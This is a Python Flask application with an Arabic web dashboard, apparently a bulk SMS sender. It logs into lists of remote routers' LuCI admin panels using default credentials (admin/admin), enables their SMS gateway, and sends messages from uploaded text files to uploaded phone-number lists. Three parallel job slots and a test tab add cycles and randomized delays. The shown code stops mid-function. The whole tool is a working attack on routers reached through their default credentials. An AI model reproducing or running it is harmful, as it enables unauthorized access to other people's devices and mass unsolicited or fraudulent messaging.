#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
As3ad Platform - Router SMS Sender (Multi-Slot + Test)
- 3 تبويبات تشغيل منتظمة (1, 2, 3)
- تبويب اختبار مستقل: راوتر واحد + ملف أرقام + ملف نصوص
  يرسل رقم رقم بفاصل زمني بين كل رسالة
"""

import os
import json
import time
import random
import threading
from datetime import datetime
from functools import wraps
from flask import Flask, request, render_template_string, session, redirect, url_for, Response, jsonify

try:
    import requests
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except ImportError:
    pass

app = Flask(__name__)
app.secret_key = "As3ad_Enterprise_Secret_2024"

DEFAULT_SMS_USER = "smsuser"
DEFAULT_SMS_PASS = "123456"
DEFAULT_ROUTER_USER = "admin"
DEFAULT_ROUTER_PASS = "admin"

SLOT_IDS = [1, 2, 3]

# ====================== ملفات ======================
def slot_files(slot):
    return {
        "targets":  f"targets_{slot}.txt",
        "phones":   f"phones_{slot}.txt",
        "texts":    f"texts_{slot}.txt",
        "checked":  f"sms_checked_{slot}.txt",
        "success":  f"sms_success_{slot}.txt",
        "job":      f"job_status_{slot}.json",
        "settings": f"slot_settings_{slot}.json",
    }

def test_files():
    return {
        "target":   "test_target.txt",
        "phones":   "test_phones.txt",
        "texts":    "test_texts.txt",
        "checked":  "test_checked.txt",
        "success":  "test_success.txt",
        "job":      "test_job.json",
        "settings": "test_settings.json",
    }

def new_job_state():
    return {
        "running": False, "stop_requested": False,
        "total": 0, "done": 0, "success": 0, "failed": 0,
        "current_target": "", "current_cycle": 0, "started_at": None,
        "messages_per_ip": 1, "cycles": 1,
        "delay_min": 8, "delay_max": 18,
        "delay_between_routers": 30,
        "phones_count": 0, "texts_count": 0,
    }

def new_test_job_state():
    return {
        "running": False, "stop_requested": False,
        "total": 0, "done": 0, "success": 0, "failed": 0,
        "current_phone": "", "started_at": None,
        "delay_between_messages": 10,
        "target": "",
    }

current_jobs = {s: new_job_state() for s in SLOT_IDS}
job_locks = {s: threading.RLock() for s in SLOT_IDS}

test_job = new_test_job_state()
test_job_lock = threading.RLock()

def valid_slot(slot):
    return slot in SLOT_IDS

def save_slot_job(slot):
    with job_locks[slot]:
        snap = dict(current_jobs[slot])
    save_json(slot_files(slot)["job"], snap)

def save_test_job():
    with test_job_lock:
        snap = dict(test_job)
    save_json(test_files()["job"], snap)

# ====================== دوال مساعدة ======================
def load_json(path, default=None):
    if default is None:
        default = {}
    if os.path.exists(path):
        try:
            with open(path, "r", encoding="utf-8") as f:
                return json.load(f)
        except Exception:
            pass
    return default

def save_json(path, data):
    with open(path, "w", encoding="utf-8") as f:
        json.dump(data, f, ensure_ascii=False, indent=2)

def load_lines(path):
    if not os.path.exists(path):
        return []
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        return [line.strip() for line in f if line.strip() and not line.startswith("#")]

def append_line(path, line):
    with open(path, "a", encoding="utf-8") as f:
        f.write(line + "\n")
        f.flush()
        try:
            os.fsync(f.fileno())
        except Exception:
            pass

def normalize_target(target):
    target = target.strip()
    if not target:
        return None
    if ":" in target:
        host, port = target.rsplit(":", 1)
        return f"{host.strip()}:{port.strip()}"
    return f"{target.strip()}:443"

def load_checked(slot):
    s = set()
    for line in load_lines(slot_files(slot)["checked"]):
        key = line.split("|")[0].strip()
        n = normalize_target(key)
        if n:
            s.add(n)
    return s

def load_success_count(slot):
    return len(load_lines(slot_files(slot)["success"]))

def load_test_checked():
    """يعيد set من الأرقام المُختبرة (OK أو FAIL)"""
    s = set()
    for line in load_lines(test_files()["checked"]):
        p = line.split("|")[0].strip()
        if p:
            s.add(p)
    return s

# ====================== منطق الراوتر ======================
def router_login(session, host, port):
    for protocol in ("https", "http"):
        try:
            base = f"{protocol}://{host}:{port}"
            url = f"{base}/cgi-bin/luci"
            data = {"luci_username": DEFAULT_ROUTER_USER, "luci_password": DEFAULT_ROUTER_PASS}
            headers = {
                "Content-Type": "application/x-www-form-urlencoded",
                "Origin": base, "Referer": url,
                "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
            }
            r = session.post(url, data=data, headers=headers, timeout=12, allow_redirects=False)
            if r.status_code in (301, 302):
                loc = r.headers.get("Location", "")
                if "stok=" in loc:
                    stok = loc.split("stok=")[1].split("/")[0].split(";")[0]
                    return protocol, stok
            if r.status_code == 200 and "stok=" in r.url:
                stok = r.url.split("stok=")[1].split("/")[0]
                return protocol, stok
        except Exception:
            continue
    return None, None

def enable_sms_gateway(session, protocol, host, port, stok):
    base = f"{protocol}://{host}:{port}"
    url = f"{base}/cgi-bin/luci/;stok={stok}/admin/services/sms/smsgateway"
    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
        "Origin": base, "Referer": url + "/",
    }
    try:
        session.get(url + "/", headers=headers, timeout=10)
    except Exception:
        pass
    try:
        files = {
            "cbi.submit": (None, "1"),
            "cbi.cbe.sms.gateway.enabled": (None, "1"),
            "cbid.sms.gateway.enabled": (None, "1"),
            "cbid.sms.gateway.username": (None, DEFAULT_SMS_USER),
            "cbid.sms.gateway.password": (None, DEFAULT_SMS_PASS),
            "cbi.apply": (None, "Save & Apply"),
        }
        r = session.post(url, files=files, headers=headers, timeout=15)
        if r.status_code == 200:
            return True
    except Exception:
        pass
    try:
        data = {
            "cbi.submit": "1", "cbi.cbe.sms.gateway.enabled": "1",
            "cbid.sms.gateway.enabled": "1",
            "cbid.sms.gateway.username": DEFAULT_SMS_USER,
            "cbid.sms.gateway.password": DEFAULT_SMS_PASS,
            "cbi.apply": "Save & Apply",
        }
        headers["Content-Type"] = "application/x-www-form-urlencoded"
        r = session.post(url, data=data, headers=headers, timeout=15)
        if r.status_code == 200:
            return True
    except Exception:
        pass
    return False

def send_sms(session, protocol, host, port, phone, text):
    url = f"{protocol}://{host}:{port}/cgi-bin/sms_send"
    params = {
        "username": DEFAULT_SMS_USER, "password": DEFAULT_SMS_PASS,
        "number": phone, "text": text,
    }
    try:
        r = session.get(url, params=params, timeout=12)
        return r.status_code == 200, (r.text or "")[:120]
    except Exception as e:
        return False, str(e)[:120]

# ====================== تشغيل Slot ======================
def process_router_cycle(target, messages_per_ip, phone_getter, texts_list,
                          delay_min, delay_max, stop_event):
    full = normalize_target(target)
    if not full:
        return False, "INVALID TARGET"
    host, port = full.split(":")
    session = requests.Session()
    session.verify = False

    protocol, stok = router_login(session, host, port)
    if not stok:
        return False, "LOGIN FAIL"
    if not enable_sms_gateway(session, protocol, host, port, stok):
        time.sleep(1)
        if not enable_sms_gateway(session, protocol, host, port, stok):
            return False, "GATEWAY FAIL"
    time.sleep(1.5)

    success_count = 0
    for i in range(messages_per_ip):
        if stop_event.is_set():
            break
        phone = phone_getter()
        text = random.choice(texts_list)
        ok, _ = send_sms(session, protocol, host, port, phone, text)
        if ok:
            success_count += 1
        delay = random.uniform(delay_min, delay_max)
        if stop_event.wait(delay):
            break

    if success_count > 0:
        return True, f"SENT {success_count}/{messages_per_ip}"
    return False, "SMS FAIL"

def run_job(slot, messages_per_ip, cycles, delay_min, delay_max, delay_between_routers):
    files = slot_files(slot)
    stop_event = threading.Event()

    phones = load_lines(files["phones"])
    texts = load_lines(files["texts"])
    all_targets = load_lines(files["targets"])
    already = load_checked(slot)
    remaining = [t for t in all_targets if normalize_target(t) not in already]

    with job_locks[slot]:
        current_jobs[slot].update({
            "stop_requested": False, "running": True,
            "started_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            "messages_per_ip": messages_per_ip, "cycles": cycles,
            "delay_min": delay_min, "delay_max": delay_max,
            "delay_between_routers": delay_between_routers,
            "phones_count": len(phones), "texts_count": len(texts),
            "done": 0, "success": 0, "failed": 0, "current_cycle": 0,
            "current_target": "",
            "total": len(remaining) * cycles,
        })
    save_slot_job(slot)

    if not remaining or not phones or not texts:
        with job_locks[slot]:
            current_jobs[slot]["running"] = False
        save_slot_job(slot)
        return

    phone_idx = 0
    def next_phone():
        nonlocal phone_idx
        p = phones[phone_idx % len(phones)]
        phone_idx += 1
        return p

    routers_success = set()
    job = current_jobs[slot]

    try:
        for cycle in range(cycles):
            if job.get("stop_requested"):
                stop_event.set()
                break
            with job_locks[slot]:
                job["current_cycle"] = cycle + 1
            save_slot_job(slot)

            for idx, target in enumerate(remaining):
                if job.get("stop_requested"):
                    stop_event.set()
                    break

                with job_locks[slot]:
                    job["current_target"] = target
                save_slot_job(slot)

                ok, msg = process_router_cycle(
                    target, messages_per_ip, next_phone, texts,
                    delay_min, delay_max, stop_event
                )

                with job_locks[slot]:
                    job["done"] += 1
                    if ok:
                        job["success"] += 1
                        routers_success.add(normalize_target(target))
                    else:
                        job["failed"] += 1
                save_slot_job(slot)

                if ok:
                    append_line(files["success"], f"{target} | cycle {cycle+1} | {msg}")

                is_last = (cycle == cycles - 1 and idx == len(remaining) - 1)
                if not is_last and not job.get("stop_requested"):
                    if stop_event.wait(delay_between_routers):
                        break

        for t in routers_success:
            append_line(files["checked"], t)
    except Exception as e:
        with job_locks[slot]:
            job["current_target"] = f"ERROR: {e}"
    finally:
        with job_locks[slot]:
            job["running"] = False
            job["current_target"] = ""
        save_slot_job(slot)

# ====================== تشغيل Test ======================
def run_test_job(target, delay_between_messages):
    files = test_files()
    stop_event = threading.Event()

    full = normalize_target(target)
    if not full:
        with test_job_lock:
            test_job["running"] = False
        save_test_job()
        return
    host, port = full.split(":")

    phones = load_lines(files["phones"])
    texts = load_lines(files["texts"])
    already = load_test_checked()
    remaining = [p for p in phones if p not in already]

    with test_job_lock:
        test_job.update({
            "stop_requested": False, "running": True,
            "started_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            "delay_between_messages": delay_between_messages,
            "target": full,
            "done": 0, "success": 0, "failed": 0,
            "current_phone": "",
            "total": len(remaining),
        })
    save_test_job()

    if not remaining or not texts:
        with test_job_lock:
            test_job["running"] = False
        save_test_job()
        return

    session = None
    protocol = None
    stok = None
    consecutive_login_fails = 0

    def do_login():
        nonlocal session, protocol, stok, consecutive_login_fails
        session = requests.Session()
        session.verify = False
        protocol, stok = router_login(session, host, port)
        if stok:
            if not enable_sms_gateway(session, protocol, host, port, stok):
                time.sleep(1)
                enable_sms_gateway(session, protocol, host, port, stok)
            time.sleep(1.5)
            consecutive_login_fails = 0
            return True
        consecutive_login_fails += 1
        return False

    try:
        do_login()

        for phone in remaining:
            if test_job.get("stop_requested"):
                stop_event.set()
                break

            with test_job_lock:
                test_job["current_phone"] = phone
            save_test_job()

            if stok is None:
                if not do_login():
                    if consecutive_login_fails >= 3:
                        with test_job_lock:
                            test_job["current_phone"] = "STOPPED: router unreachable"
                        break

            ok = False
            if stok is not None:
                text = random.choice(texts)
                ok, _ = send_sms(session, protocol, host, port, phone, text)
                if not ok:
                    stok = None

            with test_job_lock:
                test_job["done"] += 1
                if ok:
                    test_job["success"] += 1
                else:
                    test_job["failed"] += 1
            save_test_job()

            append_line(files["checked"], f"{phone} | {'OK' if ok else 'FAIL'}")
            if ok:
                append_line(files["success"], f"{phone} | SENT")

            if not test_job.get("stop_requested"):
                if stop_event.wait(delay_between_messages):
                    break
    except Exception as e:
        with test_job_lock:
            test_job["current_phone"] = f"ERROR: {e}"
    finally:
        with test_job_lock:
            test_job["running"] = False
            test_job["current_phone"] = ""
        save_test_job()

# ====================== حماية ======================
def require_login(f):
    @wraps(f)
    def wrapper(*args, **kwargs):
        if not session.get("logged_in"):
            return jsonify({"error": "unauthorized"}), 401
        return f(*args, **kwargs)
    return wrapper

# ====================== HTML: Login ======================
LOGIN_HTML = """
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>As3ad | Login</title>
<link href="https://fonts.googleapis.com/css2?family=Cairo:wght@400;600;700;900&display=swap" rel="stylesheet">
<style>
:root{--bg:#050810;--panel:rgba(15,23,42,.85);--primary:#00f0ff;--text:#e2e8f0;--muted:#64748b;--danger:#f43f5e;--border:rgba(0,240,255,.2)}
*{box-sizing:border-box;margin:0;padding:0;font-family:'Cairo',sans-serif}
body{background:var(--bg);color:var(--text);display:flex;justify-content:center;align-items:center;height:100vh;background-image:radial-gradient(circle at 10% 20%,rgba(0,240,255,.12) 0%,transparent 40%),radial-gradient(circle at 90% 80%,rgba(16,185,129,.08) 0%,transparent 40%)}
.box{background:var(--panel);backdrop-filter:blur(20px);padding:45px 35px;border-radius:22px;box-shadow:0 25px 50px rgba(0,0,0,.5),inset 0 0 0 1px var(--border);width:100%;max-width:400px;text-align:center}
.logo{font-size:42px;margin-bottom:12px;filter:drop-shadow(0 0 10px var(--primary))}
h2{font-weight:900;font-size:26px;margin-bottom:6px}
.sub{color:var(--muted);margin-bottom:28px;font-size:14px;font-weight:600}
.ig{margin-bottom:16px;text-align:right}
label{display:block;margin-bottom:6px;font-size:13px;color:#94a3b8;font-weight:700}
input{width:100%;padding:14px;background:rgba(0,0,0,.3);border:1px solid #334155;border-radius:11px;color:#fff;outline:none;font-size:15px}
input:focus{border-color:var(--primary);box-shadow:0 0 12px rgba(0,240,255,.2)}
button{width:100%;padding:15px;background:var(--primary);color:#000;border:none;border-radius:11px;font-size:16px;font-weight:900;cursor:pointer;margin-top:8px}
button:hover{opacity:.9;transform:translateY(-1px)}
.err{color:var(--danger);background:rgba(244,63,94,.1);padding:10px;border-radius:8px;margin-bottom:16px;font-size:13px;border:1px solid rgba(244,63,94,.3)}
</style>
</head>
<body>
<div class="box">
<div class="logo">⚡</div>
<h2>As3ad Platform</h2>
<p class="sub">نظام إرسال SMS عبر الراوترات</p>
{% if error %}<div class="err">{{ error }}</div>{% endif %}
<form method="POST">
<div class="ig"><label>اسم المستخدم</label><input type="text" name="username" required autocomplete="off"></div>
<div class="ig"><label>كلمة المرور</label><input type="password" name="password" required></div>
<button type="submit">دخول</button>
</form>
</div>
</body>
</html>
"""

# ====================== HTML: Dashboard ======================
DASHBOARD_HTML = """
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>As3ad | SMS Sender</title>
<link href="https://fonts.googleapis.com/css2?family=Cairo:wght@400;600;700;900&display=swap" rel="stylesheet">
<style>
:root{--bg:#050810;--panel:#0f172a;--primary:#00f0ff;--success:#10b981;--danger:#f43f5e;--warning:#f59e0b;--text:#e2e8f0;--muted:#64748b;--border:#1e293b;--purple:#a855f7}
*{box-sizing:border-box;margin:0;padding:0;font-family:'Cairo',sans-serif}
body{background:var(--bg);color:var(--text);min-height:100vh}
.top{background:var(--panel);border-bottom:1px solid var(--border);padding:16px 24px;display:flex;justify-content:space-between;align-items:center}
.brand{font-size:22px;font-weight:900;display:flex;align-items:center;gap:8px}
.brand span{color:var(--primary);filter:drop-shadow(0 0 6px var(--primary))}
.logout{color:var(--danger);text-decoration:none;font-weight:700;font-size:14px}
.wrap{max-width:960px;margin:0 auto;padding:28px 18px}
h1{font-size:22px;font-weight:900;margin-bottom:18px}
.card{background:var(--panel);border:1px solid var(--border);border-radius:16px;padding:24px;margin-bottom:20px}
.card-title{font-size:17px;font-weight:800;margin-bottom:18px;padding-bottom:12px;border-bottom:1px solid var(--border)}
.fg{margin-bottom:16px}
label{display:block;margin-bottom:7px;font-size:13px;color:var(--muted);font-weight:700}
input,select,textarea{width:100%;padding:12px;background:rgba(0,0,0,.3);border:1px solid #334155;border-radius:10px;color:#fff;outline:none;font-size:14px}
input:focus,select:focus,textarea:focus{border-color:var(--primary)}
textarea{min-height:90px;resize:vertical;direction:ltr;text-align:left;font-family:monospace}
.row{display:grid;grid-template-columns:1fr 1fr;gap:14px}
.row3{display:grid;grid-template-columns:1fr 1fr 1fr;gap:14px}
.btn{padding:13px 18px;border:none;border-radius:10px;font-weight:800;cursor:pointer;font-size:14px;display:inline-flex;align-items:center;gap:8px;transition:.2s}
.btn-p{background:var(--primary);color:#000}
.btn-s{background:var(--success);color:#fff}
.btn-d{background:var(--danger);color:#fff}
.btn-w{background:var(--warning);color:#000}
.btn-v{background:var(--purple);color:#fff}
.btn:disabled{opacity:.45;cursor:not-allowed}
.btns{display:flex;flex-wrap:wrap;gap:10px;margin-top:12px}
.stat{display:grid;grid-template-columns:repeat(4,1fr);gap:12px;margin-bottom:18px}
.stat-box{background:rgba(0,0,0,.35);border:1px solid var(--border);border-radius:12px;padding:14px;text-align:center}
.stat-box .n{font-size:22px;font-weight:900;color:var(--primary)}
.stat-box .l{font-size:12px;color:var(--muted);margin-top:4px}
.info{background:rgba(0,240,255,.05);border:1px solid rgba(0,240,255,.18);border-radius:10px;padding:14px;font-size:13px;line-height:1.7;margin-bottom:16px}
.info.t{background:rgba(168,85,247,.06);border-color:rgba(168,85,247,.25)}
.ok{color:var(--success)}.fail{color:var(--danger)}
.progress-bar{height:8px;background:#1e293b;border-radius:4px;overflow:hidden;margin:12px 0}
.progress-bar div{height:100%;background:var(--primary);transition:width .3s}
.tabs{display:flex;gap:6px;margin-bottom:20px;border-bottom:2px solid var(--border);overflow-x:auto}
.tab{background:transparent;border:none;padding:14px 22px;color:var(--muted);font-size:15px;font-weight:800;cursor:pointer;border-bottom:3px solid transparent;font-family:inherit;white-space:nowrap;display:flex;align-items:center;gap:8px}
.tab.active{color:var(--primary);border-bottom-color:var(--primary)}
.tab.test.active{color:var(--purple);border-bottom-color:var(--purple)}
.tab .badge{font-size:11px;font-weight:700;padding:2px 8px;border-radius:10px;background:rgba(255,255,255,.06)}
.tab.active .badge{background:rgba(0,240,255,.15);color:var(--primary)}
.tab.test.active .badge{background:rgba(168,85,247,.18);color:var(--purple)}
.req{color:var(--danger);font-size:12px;font-weight:700}
.hint{font-size:12px;color:var(--muted);margin-top:6px}
.split{display:grid;grid-template-columns:1fr 1fr;gap:18px}
@media(max-width:700px){.row,.row3,.split{grid-template-columns:1fr}.stat{grid-template-columns:1fr 1fr}}
</style>
</head>
<body>
<div class="top">
  <div class="brand"><span>⚡</span> As3ad SMS</div>
  <a href="/logout" class="logout">خروج</a>
</div>

<div class="wrap">
  <div class="tabs">
    <button class="tab active" data-slot="1" onclick="switchTab(1)">تبويب 1 <span class="badge" id="badge1"></span></button>
    <button class="tab" data-slot="2" onclick="switchTab(2)">تبويب 2 <span class="badge" id="badge2"></span></button>
    <button class="tab" data-slot="3" onclick="switchTab(3)">تبويب 3 <span class="badge" id="badge3"></span></button>
    <button class="tab test" data-slot="test" onclick="switchTab('test')">🧪 اختبار <span class="badge" id="badgeTest"></span></button>
  </div>

  <!-- ============ قسم التبويبات العادية (1, 2, 3) ============ -->
  <div id="slotSection">
    <h1>إرسال SMS عبر الراوترات — تبويب <span id="activeSlotLabel">1</span></h1>

    <div class="stat">
      <div class="stat-box"><div class="n" id="sTotal">0</div><div class="l">إجمالي المتبقي</div></div>
      <div class="stat-box"><div class="n" id="sDone">0</div><div class="l">تم فحصه</div></div>
      <div class="stat-box"><div class="n ok" id="sSuccess">0</div><div class="l">ناجح</div></div>
      <div class="stat-box"><div class="n fail" id="sFailed">0</div><div class="l">فشل</div></div>
    </div>
    <div class="progress-bar"><div id="prog" style="width:0%"></div></div>
    <div class="info" id="statusLine">الحالة: جاهز</div>

    <div class="card">
      <div class="card-title">1) ملف العناوين (IP:Port) <span class="req">(إلزامي)</span></div>
      <div class="fg">
        <label>ارفع ملف .txt (كل سطر ip:port)</label>
        <input type="file" id="targetsFile" accept=".txt">
      </div>
      <div class="fg">
        <label>أو الصق العناوين هنا</label>
        <textarea id="targetsPaste" placeholder="192.168.1.1:443&#10;10.0.0.5:8443"></textarea>
      </div>
      <button class="btn btn-p" onclick="saveTargets()">💾 حفظ العناوين</button>
      <span id="targetsInfo" style="margin-right:12px;font-size:13px;color:var(--muted)"></span>
    </div>

    <div class="split">
      <div class="card">
        <div class="card-title">2) ملف الأرقام <span class="req">(إلزامي)</span></div>
        <div class="fg">
          <label>ارفع ملف .txt — كل سطر = رقم</label>
          <input type="file" id="phonesFile" accept=".txt">
        </div>
        <button class="btn btn-p" onclick="savePhones()">💾 حفظ الأرقام</button>
        <span id="phonesInfo" style="margin-right:12px;font-size:13px;color:var(--muted)"></span>
        <p class="hint">توزيع الأرقام بالتناوب على الرسائل.</p>
      </div>

      <div class="card">
        <div class="card-title">3) ملف النصوص <span class="req">(إلزامي)</span></div>
        <div class="fg">
          <label>ارفع ملف .txt — كل سطر = رسالة</label>
          <input type="file" id="textsFile" accept=".txt">
        </div>
        <button class="btn btn-p" onclick="saveTexts()">💾 حفظ النصوص</button>
        <span id="textsInfo" style="margin-right:12px;font-size:13px;color:var(--muted)"></span>
        <p class="hint">اختيار عشوائي من الملف لكل رسالة.</p>
      </div>
    </div>

    <div class="card">
      <div class="card-title">4) إعدادات الإرسال</div>
      <div class="row3">
        <div class="fg">
          <label>رسائل لكل راوتر (بالدورة)</label>
          <input type="number" id="msgPerIp" value="1" min="1" max="20">
        </div>
        <div class="fg">
          <label>عدد الدورات</label>
          <input type="number" id="cycles" value="1" min="1" max="50">
        </div>
        <div class="fg">
          <label>تأخير بين الراوترات (ثانية)</label>
          <input type="number" id="delayBetweenRouters" value="30" min="0" max="3600">
        </div>
      </div>
      <div class="row">
        <div class="fg">
          <label>تأخير بين الرسائل — من (ث)</label>
          <input type="number" id="delayMin" value="8" min="3" max="60">
        </div>
        <div class="fg">
          <label>تأخير بين الرسائل — إلى (ث)</label>
          <input type="number" id="delayMax" value="18" min="5" max="90">
        </div>
      </div>
      <p class="hint">🔹 المعالجة تسلسلية (راوتر واحد في كل مرة) لتفادي الضغط.</p>
    </div>

    <div class="card">
      <div class="card-title">5) التحكم</div>
      <div class="btns">
        <button class="btn btn-s" id="btnStart" onclick="startJob()">▶ تشغيل / استئناف</button>
        <button class="btn btn-d" id="btnStop" onclick="stopJob()" disabled>⏹ إيقاف</button>
        <button class="btn btn-w" onclick="resetProgress()">↺ تصفير التقدم</button>
        <button class="btn btn-p" onclick="downloadSuccess()">⬇ تحميل النتائج الناجحة</button>
      </div>
    </div>
  </div>

  <!-- ============ قسم الاختبار ============ -->
  <div id="testSection" style="display:none">
    <h1>🧪 اختبار راوتر واحد — رقم رقم</h1>

    <div class="stat">
      <div class="stat-box"><div class="n" id="tTotal">0</div><div class="l">أرقام متبقية</div></div>
      <div class="stat-box"><div class="n" id="tDone">0</div><div class="l">تم اختباره</div></div>
      <div class="stat-box"><div class="n ok" id="tSuccess">0</div><div class="l">ناجح</div></div>
      <div class="stat-box"><div class="n fail" id="tFailed">0</div><div class="l">فشل</div></div>
    </div>
    <div class="progress-bar"><div id="tProg" style="width:0%"></div></div>
    <div class="info t" id="tStatusLine">الحالة: جاهز</div>

    <div class="card">
      <div class="card-title">1) عنوان الراوتر <span class="req">(إلزامي)</span></div>
      <div class="fg">
        <label>IP:Port</label>
        <input type="text" id="tTarget" placeholder="192.168.1.1:443" dir="ltr" style="text-align:left">
      </div>
      <button class="btn btn-v" onclick="saveTestTarget()">💾 حفظ العنوان</button>
      <span id="tTargetInfo" style="margin-right:12px;font-size:13px;color:var(--muted)"></span>
    </div>

    <div class="split">
      <div class="card">
        <div class="card-title">2) ملف الأرقام <span class="req">(إلزامي)</span></div>
        <div class="fg">
          <label>ارفع ملف .txt — كل سطر = رقم</label>
          <input type="file" id="tPhonesFile" accept=".txt">
        </div>
        <button class="btn btn-v" onclick="saveTestPhones()">💾 حفظ الأرقام</button>
        <span id="tPhonesInfo" style="margin-right:12px;font-size:13px;color:var(--muted)"></span>
        <p class="hint">سيتم اختبار كل رقم على حدة.</p>
      </div>

      <div class="card">
        <div class="card-title">3) ملف النصوص <span class="req">(إلزامي)</span></div>
        <div class="fg">
          <label>ارفع ملف .txt — كل سطر = رسالة</label>
          <input type="file" id="tTextsFile" accept=".txt">
        </div>
        <button class="btn btn-v" onclick="saveTestTexts()">💾 حفظ النصوص</button>
        <span id="tTextsInfo" style="margin-right:12px;font-size:13px;color:var(--muted)"></span>
        <p class="hint">اختيار عشوائي لكل رسالة.</p>
      </div>
    </div>

    <div class="card">
      <div class="card-title">4) إعدادات الاختبار</div>
      <div class="fg">
        <label>تأخير بين كل رسالة وأخرى (ثانية)</label>
        <input type="number" id="tDelay" value="10" min="1" max="600">
      </div>
      <p class="hint">🔹 يتم تسجيل الدخول مرة واحدة لكل جلسة، ويُعاد عند الحاجة. رسالة واحدة لكل رقم.</p>
    </div>

    <div class="card">
      <div class="card-title">5) التحكم</div>
      <div class="btns">
        <button class="btn btn-s" id="tBtnStart" onclick="startTest()">▶ بدء الاختبار</button>
        <button class="btn btn-d" id="tBtnStop" onclick="stopTest()" disabled>⏹ إيقاف</button>
        <button class="btn btn-w" onclick="resetTest()">↺ تصفير</button>
        <button class="btn btn-v" onclick="downloadTestSuccess()">⬇ تحميل النتائج الناجحة</button>
      </div>
    </div>
  </div>

</div>

<script>
let activeSlot = 1;
const slotStatus = {1: null, 2: null, 3: null};
let testStatus = null;
const forms = {
  1: {msgPerIp:1, cycles:1, delayBetweenRouters:30, delayMin:8, delayMax:18},
  2: {msgPerIp:1, cycles:1, delayBetweenRouters:30, delayMin:8, delayMax:18},
  3: {msgPerIp:1, cycles:1, delayBetweenRouters:30, delayMin:8, delayMax:18}
};
let testForm = {target: '', delay: 10};

/* ---------- Slot form ---------- */
function readForm() {
  return {
    msgPerIp: document.getElementById('msgPerIp').value,
    cycles: document.getElementById('cycles').value,
    delayBetweenRouters: document.getElementById('delayBetweenRouters').value,
    delayMin: document.getElementById('delayMin').value,
    delayMax: document.getElementById('delayMax').value
  };
}
function writeForm(s) {
  document.getElementById('msgPerIp').value = s.msgPerIp || 1;
  document.getElementById('cycles').value = s.cycles || 1;
  document.getElementById('delayBetweenRouters').value = s.delayBetweenRouters || 30;
  document.getElementById('delayMin').value = s.delayMin || 8;
  document.getElementById('delayMax').value = s.delayMax || 18;
}

/* ---------- Test form ---------- */
function readTestForm() {
  return {
    target: document.getElementById('tTarget').value,
    delay: document.getElementById('tDelay').value
  };
}
function writeTestForm(s) {
  document.getElementById('tTarget').value = s.target || '';
  document.getElementById('tDelay').value = s.delay || 10;
}

/* ---------- Tabs ---------- */
function switchTab(slot) {
  if (slot === activeSlot) return;
  if (activeSlot === 'test') testForm = readTestForm();
  else forms[activeSlot] = readForm();
  activeSlot = slot;

  document.querySelectorAll('.tab').forEach(t => {
    t.classList.toggle('active', String(t.dataset.slot) === String(slot));
  });

  const isTest = slot === 'test';
  document.getElementById('slotSection').style.display = isTest ? 'none' : 'block';
  document.getElementById('testSection').style.display = isTest ? 'block' : 'none';

  if (isTest) {
    writeTestForm(testForm);
    document.getElementById('tTargetInfo').innerText = '';
    document.getElementById('tPhonesInfo').innerText = '';
    document.getElementById('tTextsInfo').innerText = '';
    ['tPhonesFile','tTextsFile'].forEach(id => document.getElementById(id).value = '');
    renderTestStats();
  } else {
    document.getElementById('activeSlotLabel').innerText = slot;
    writeForm(forms[slot]);
    document.getElementById('targetsPaste').value = '';
    document.getElementById('targetsInfo').innerText = '';
    document.getElementById('phonesInfo').innerText = '';
    document.getElementById('textsInfo').innerText = '';
    ['targetsFile','phonesFile','textsFile'].forEach(id => document.getElementById(id).value = '');
    renderActiveStats();
  }
}

/* ---------- Slot actions ---------- */
async function saveTargets() {
  const file = document.getElementById('targetsFile').files[0];
  const paste = document.getElementById('targetsPaste').value;
  const fd = new FormData();
  if (file) fd.append('file', file);
  fd.append('paste', paste);
  const r = await fetch(`/api/save-targets/${activeSlot}`, {method:'POST', body:fd});
  const d = await r.json();
  document.getElementById('targetsInfo').innerText = d.message || d.error || '';
  refreshAll();
}
async function savePhones() {
  const file = document.getElementById('phonesFile').files[0];
  if (!file) { alert('اختر ملف أرقام'); return; }
  const fd = new FormData();
  fd.append('file', file);
  const r = await fetch(`/api/save-phones/${activeSlot}`, {method:'POST', body:fd});
  const d = await r.json();
  document.getElementById('phonesInfo').innerText = d.message || d.error || '';
  refreshAll();
}
async function saveTexts() {
  const file = document.getElementById('textsFile').files[0];
  if (!file) { alert('اختر ملف نصوص'); return; }
  const fd = new FormData();
  fd.append('file', file);
  const r = await fetch(`/api/save-texts/${activeSlot}`, {method:'POST', body:fd});
  const d = await r.json();
  document.getElementById('textsInfo').innerText = d.message || d.error || '';
  refreshAll();
}
async function startJob() {
  const body = {
    messages_per_ip: parseInt(document.getElementById('msgPerIp').value) || 1,
    cycles: parseInt(document.getElementById('cycles').value) || 1,
    delay_between_routers: parseInt(document.getElementById('delayBetweenRouters').value) || 30,
    delay_min: parseInt(document.getElementById('delayMin').value) || 8,
    delay_max: parseInt(document.getElementById('delayMax').value) || 18
  };
  const r = await fetch(`/api/start/${activeSlot}`, {
    method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify(body)
  });
  const d = await r.json();
  if (!r.ok) { alert(d.error || 'خطأ'); return; }
  startPolling();
  refreshAll();
}
async function stopJob() {
  await fetch(`/api/stop/${activeSlot}`, {method:'POST'});
  refreshAll();
}
async function resetProgress() {
  if (!confirm('تصفير كل التقدم لهذا التبويب؟')) return;
  const r = await fetch(`/api/reset/${activeSlot}`, {method:'POST'});
  const d = await r.json();
  if (d.error) { alert(d.error); return; }
  refreshAll();
}
function downloadSuccess() { window.location.href = `/api/download-success/${activeSlot}`; }

/* ---------- Test actions ---------- */
async function saveTestTarget() {
  const target = document.getElementById('tTarget').value.trim();
  if (!target) { alert('أدخل عنوان الراوتر'); return; }
  const r = await fetch('/api/test/save-target', {
    method:'POST', headers:{'Content-Type':'application/json'},
    body: JSON.stringify({target})
  });
  const d = await r.json();
  document.getElementById('tTargetInfo').innerText = d.message || d.error || '';
  refreshAll();
}
async function saveTestPhones() {
